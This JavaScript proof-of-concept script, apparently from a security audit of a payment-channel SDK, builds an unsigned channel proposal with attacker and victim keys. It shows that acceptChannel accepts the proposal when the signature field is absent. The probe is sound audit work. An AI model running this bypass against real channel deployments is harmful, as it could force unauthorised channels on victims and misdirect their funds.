// Proof probe: an unsigned CHANNEL_PROPOSAL is accepted with only the
// relay-claimed transport identity bound (the exact option set that
// _handleChannelProposal passes when `enforcing` is true).
const { acceptChannel } = require('/Users/peter.cheek/Downloads/CRYSTAL_LABS/TOTEM/totem-sdk/packages/omnia/dist/cjs/channel.js');
const { buildEltooScript } = require('/Users/peter.cheek/Downloads/CRYSTAL_LABS/TOTEM/totem-sdk/packages/omnia/dist/cjs/script.js');

const attackerPkd = '0x' + '11'.repeat(32);
const victimPkd = '0x' + '42'.repeat(32);
const claimedPeer = '0x' + '99'.repeat(32); // whatever the relay puts in env.from

const channelId = 'chan-attacker';
const localParty = { partyId: 'alice', publicKeyDigest: attackerPkd, addressIndex: 0, transportPubkey: claimedPeer };
const remoteParty = { partyId: 'bob', publicKeyDigest: victimPkd, addressIndex: 1 };

const proposal = {
  channelId,
  localParty,
  remoteParty,
  localAmount: 400n,
  remoteAmount: 600n,
  tokenId: '0x00',
  fundingScript: buildEltooScript([localParty, remoteParty], undefined, { domainId: channelId }),
  programId: 'eltoo-payment',
  programVersion: 1,
  fundingTxId: '0x' + 'ff'.repeat(32),
  fundingCoinId: '0x' + 'ee'.repeat(32),
};

const opts = {
  allowShortContestDelay: true,
  localPublicKeyDigest: victimPkd,
  remoteTransportPubkey: claimedPeer,
};

(async () => {
  console.log('proposerSignature present?', 'proposerSignature' in proposal);
  try {
    const ch = await acceptChannel(proposal, undefined, 1, opts);
    console.log('RESULT: unsigned proposal ACCEPTED ->', ch.channelId, ch.status);
  } catch (e) {
    console.log('RESULT: rejected ->', e.message);
  }

  // Same proposal, garbage signature: must be rejected (proves the check exists
  // but is only applied when the field is present).
  try {
    await acceptChannel({ ...proposal, proposerSignature: 'deadbeef' }, undefined, 1, opts);
    console.log('RESULT2: bad signature ACCEPTED (unexpected)');
  } catch (e) {
    console.log('RESULT2: bad signature rejected ->', e.message);
  }
})();
